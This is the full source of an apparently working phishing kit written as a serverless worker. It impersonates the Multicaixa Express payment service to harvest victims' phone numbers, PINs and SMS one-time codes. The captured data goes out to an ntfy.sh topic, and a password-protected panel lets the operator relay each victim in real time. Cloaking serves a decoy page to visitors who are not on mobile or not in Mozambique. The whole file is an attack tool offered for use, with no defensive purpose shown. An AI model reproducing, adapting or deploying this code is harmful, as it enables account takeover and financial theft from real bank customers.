const TOPIC = "mcx-9f3a7c2e";   // <-- TEU topico ntfy
const KEY   = "painel-4b81d0";  // <-- password do painel

const json=(o,s=200)=>new Response(JSON.stringify(o),{status:s,headers:{'content-type':'application/json','cache-control':'no-store'}});
const html=s=>new Response(s,{headers:{'content-type':'text/html; charset=utf-8','cache-control':'no-store','referrer-policy':'no-referrer'}});
const sid=()=>crypto.randomUUID().replace(/-/g,'').slice(0,10);
const push=(t,b,tags)=>fetch(`https://ntfy.sh/${TOPIC}`,{method:'POST',headers:{'Title':t,'Tags':tags||'bell','Priority':'5'},body:b});

const CSS=`
*{box-sizing:border-box;margin:0}
body{font-family:-apple-system,Roboto,sans-serif;background:#0b1f33;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:18px}
.card{background:#fff;width:100%;max-width:390px;border-radius:14px;padding:26px 22px;box-shadow:0 12px 40px rgba(0,0,0,.35)}
.top{display:flex;align-items:center;gap:10px;margin-bottom:20px}
.logo{width:38px;height:38px;border-radius:9px;background:linear-gradient(135deg,#0a58a6,#f07d1e);color:#fff;font-weight:800;font-size:13px;display:flex;align-items:center;justify-content:center}
.brand{font-size:11px;color:#667;letter-spacing:.5px}
h1{font-size:19px;color:#0b1f33;margin-bottom:8px;line-height:1.3}
p.sub{font-size:13.5px;color:#5a6b7b;line-height:1.5;margin-bottom:20px}
label{display:block;font-size:12px;font-weight:600;color:#0b1f33;margin-bottom:7px}
.f{display:flex;border:1.5px solid #cfd9e2;border-radius:10px;overflow:hidden;margin-bottom:16px}
.f:focus-within{border-color:#0a58a6}
.fx{padding:14px 12px;background:#f2f6f9;color:#5a6b7b;font-size:15px;border-right:1.5px solid #cfd9e2}
input{flex:1;border:0;outline:0;padding:14px;font-size:16px;width:100%}
.pin{letter-spacing:9px;text-align:center;font-size:20px;font-weight:700}
button{width:100%;padding:15px;border:0;border-radius:10px;background:#0a58a6;color:#fff;font-size:15px;font-weight:700}
.hint{font-size:11.5px;color:#8b9aa8;margin-top:10px;text-align:center}
.err{background:#fdeaea;color:#b02a2a;font-size:12.5px;padding:10px;border-radius:8px;margin-bottom:14px;display:none}
.foot{margin-top:22px;padding-top:14px;border-top:1px solid #eef2f5;font-size:10.5px;color:#9aa8b4;text-align:center;line-height:1.6}
.tick{width:62px;height:62px;border-radius:50%;background:#e6f6ec;color:#1f9254;font-size:32px;display:flex;align-items:center;justify-content:center;margin:0 auto 16px}
`;

const shell=b=>`<!doctype html><html lang="pt"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Multicaixa Express</title><style>${CSS}</style></head><body><div class="card">${b}
<div class="foot">EMIS · SIMOrede<br>Ambiente seguro · Ligação encriptada</div></div></body></html>`;

const page1=e=>shell(`
<div class="top"><div class="logo">MCX</div><div class="brand">MULTICAIXA EXPRESS</div></div>
<h1>Confirmação de dados</h1>
<p class="sub">Caro(a) cliente, por segurança confirme os dados do seu perfil para manter a conta activa.</p>
<div class="err" id="e" style="${e?'display:block':''}">${e?'PIN incorrecto. Tem mais 2 tentativas.':''}</div>
<label>Número de telemóvel</label>
<div class="f"><span class="fx">+258</span><input id="n" type="tel" inputmode="numeric" placeholder="84 000 0000" maxlength="9"></div>
<label>PIN do Multicaixa Express</label>
<div class="f"><input id="p" type="tel" inputmode="numeric" class="pin" placeholder="••••" maxlength="4"></div>
<button onclick="go()">Continuar</button>
<div class="hint">O seu PIN nunca sai da aplicação</div>
<script>
const n=document.getElementById('n'),p=document.getElementById('p'),e=document.getElementById('e');
n.oninput=()=>n.value=n.value.replace(/\\D/g,'');
p.oninput=()=>{p.value=p.value.replace(/\\D/g,'');if(p.value.length===4)p.blur();};
async function go(){
 e.style.display='none';
 const r=await fetch('/api/pin',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({num:n.value,pin:p.value})});
 const d=await r.json();
 if(!d.ok){e.textContent=d.err;e.style.display='block';return;}
 location.href='/otp?sid='+d.id;
}
</script>`);

const page2=s=>shell(`
<div class="top"><div class="logo">MCX</div><div class="brand">MULTICAIXA EXPRESS</div></div>
<h1>Verificação de segurança</h1>
<p class="sub">Vamos enviar um código por SMS para o seu número. Introduza-o assim que chegar.</p>
<div class="err" id="e"></div>
<label>Código de confirmação</label>
<div class="f"><input id="c" type="tel" inputmode="numeric" class="pin" placeholder="••••••" maxlength="6"></div>
<button onclick="go()">Confirmar</button>
<div class="hint" id="h">Aguarde o SMS</div>
<script>
const c=document.getElementById('c'),e=document.getElementById('e'),S='${s}';
c.oninput=()=>c.value=c.value.replace(/\\D/g,'');
async function go(){
 e.style.display='none';
 const r=await fetch('/api/otp',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({sid:S,otp:c.value})});
 const d=await r.json();
 if(!d.ok){e.textContent=d.err;e.style.display='block';c.value='';return;}
 location.href='/fim';
}
setInterval(async()=>{
 const d=await (await fetch('/api/estado?sid='+S)).json();
 if(d.st==='pin-errado'){location.href='/?e=1';return;}
 if(d.st==='morto'){e.textContent='Sessão expirada. Recarregue a página.';e.style.display='block';}
 if(d.st==='pedindo'){document.getElementById('h').textContent='SMS enviado. Introduza o código.';}
},2500);
</script>`);

const fim=()=>shell(`<div style="text-align:center"><div class="tick">✓</div>
<h1>Dados confirmados</h1><p class="sub">A sua conta está activa.</p></div>
<script>setTimeout(()=>location.href='https://www.multicaixa.co.ao',4200)</script>`);

const isca=()=>html(`<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width">
<title>Multicaixa</title><style>body{font-family:system-ui;background:#0b1f33;color:#fff;display:flex;align-items:center;justify-content:center;height:100vh;margin:0;text-align:center;padding:20px}
b{display:block;font-size:22px;margin-bottom:10px}p{color:#9ab;font-size:14px}</style></head>
<body><div><b>Serviço temporariamente indisponível</b><p>Estamos a actualizar o sistema.<br>Tente novamente dentro de momentos.</p></div></body></html>`);

export default {
 async fetch(req,env){
  const u=new URL(req.url),p=u.pathname;

  if(p==='/'){
   const ua=req.headers.get('user-agent')||'';
   const mob=/Android|iPhone|iPad|Mobile/i.test(ua);
   const mz=req.headers.get('cf-ipcountry')==='MZ';
   if(u.searchParams.get('d')!=='1' && (!mob || !mz)) return isca();
   return html(page1(u.searchParams.get('e')==='1'));
  }
  if(p==='/otp') return html(page2(u.searchParams.get('sid')||''));
  if(p==='/fim') return html(fim());

  if(p==='/api/pin'&&req.method==='POST'){
   const b=await req.json();
   const num=(b.num||'').replace(/\D/g,''),pin=(b.pin||'').replace(/\D/g,'');
   if(num.length<9) return json({ok:false,err:'Número inválido. Confirme os 9 dígitos.'});
   if(pin.length!==4) return json({ok:false,err:'O PIN tem 4 dígitos.'});
   const id=sid();
   await env.S.put('s:'+id,JSON.stringify({num,pin,st:'novo',ts:Date.now()}),{expirationTtl:900});
   push('NOVO '+num,'PIN: '+pin+'\n'+id,'moneybag').catch(()=>{});
   return json({ok:true,id});
  }

  if(p==='/api/otp'&&req.method==='POST'){
   const b=await req.json();
   const raw=await env.S.get('s:'+b.sid);
   if(!raw) return json({ok:false,err:'Sessão expirada. Recarregue a página.'});
   const o=JSON.parse(raw);
   if((b.otp||'').length<4) return json({ok:false,err:'Código incompleto.'});
   o.otp=b.otp;o.st='otp';
   await env.S.put('s:'+b.sid,JSON.stringify(o),{expirationTtl:900});
   push('OTP '+o.num,b.otp,'key').catch(()=>{});
   return json({ok:true});
  }

  if(p==='/api/estado'){
   const raw=await env.S.get('s:'+u.searchParams.get('sid'));
   return json(raw?JSON.parse(raw):{st:'morto'});
  }

  if(p==='/api/acao'&&req.method==='POST'){
   const b=await req.json();
   if(b.k!==KEY) return json({ok:false});
   const raw=await env.S.get('s:'+b.sid);if(!raw) return json({ok:false});
   const o=JSON.parse(raw);o.st=b.acao;
   await env.S.put('s:'+b.sid,JSON.stringify(o),{expirationTtl:900});
   return json({ok:true});
  }

  if(p==='/api/lista'){
   if(u.searchParams.get('k')!==KEY) return json([]);
   const L=await env.S.list({prefix:'s:'}),out=[];
   for(const k of L.keys){const v=JSON.parse(await env.S.get(k.name));out.push({id:k.name.slice(2),...v});}
   return json(out.filter(x=>x.st!=='morto'&&x.st!=='pin-errado').sort((a,b)=>b.ts-a.ts));
  }

  if(p==='/painel'){
   if(u.searchParams.get('k')!==KEY) return new Response('403',{status:403});
   return html(PANEL);
  }
  return new Response('404',{status:404});
 }
};

const PANEL=`<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Painel</title><style>
body{font-family:monospace;background:#111;color:#eee;padding:14px;margin:0}
h2{font-size:14px;margin-bottom:12px;color:#888}
.c{border:1px solid #333;border-radius:8px;padding:12px;margin-bottom:10px;background:#1a1a1a}
.n{font-size:19px;font-weight:700;color:#6cf}
.p{font-size:24px;color:#fd6;letter-spacing:5px;margin:6px 0}
.o{font-size:30px;color:#6f6;letter-spacing:8px;margin:8px 0;text-align:center}
.st{font-size:10px;color:#777;text-transform:uppercase;letter-spacing:1px}
.b{display:flex;gap:7px;margin-top:10px;flex-wrap:wrap}
button{flex:1;padding:13px;border:0;border-radius:6px;font-weight:700;font-size:12px;min-width:90px}
.g{background:#1f9254;color:#fff}.y{background:#c98a00;color:#fff}.r{background:#a33;color:#fff}
</style></head><body><h2>PAINEL &middot; <span id="c">0</span></h2><div id="l"></div>
<script>
const K=new URLSearchParams(location.search).get('k');
const L=document.getElementById('l');
L.addEventListener('click',function(ev){
  const bt=ev.target.closest('button');
  if(bt) a(bt.dataset.id,bt.dataset.acao);
});
function btns(s){
  let h='';
  if(s.st==='novo'){
    h+='<button class="g" data-id="'+s.id+'" data-acao="pedindo">PEDIR CODIGO</button>';
    h+='<button class="y" data-id="'+s.id+'" data-acao="pin-errado">PIN ERRADO</button>';
  }
  if(s.st==='novo'||s.st==='pedindo'){
    h+='<button class="r" data-id="'+s.id+'" data-acao="morto">ABANDONAR</button>';
  }
  return h;
}
function card(s){
  let h='<div class="c"><div class="st">'+s.st+'</div>';
  h+='<div class="n">+258 '+s.num+'</div>';
  h+='<div class="p">'+s.pin+'</div>';
  if(s.st==='otp') h+='<div class="o">'+s.otp+'</div>';
  h+='<div class="b">'+btns(s)+'</div></div>';
  return h;
}
async function tick(){
  const d=await (await fetch('/api/lista?k='+K)).json();
  document.getElementById('c').textContent=d.length;
  L.innerHTML=d.map(card).join('');
}
async function a(id,acao){
  await fetch('/api/acao',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({k:K,sid:id,acao})});
  tick();
}
tick();setInterval(tick,3000);
</script></body></html>`;
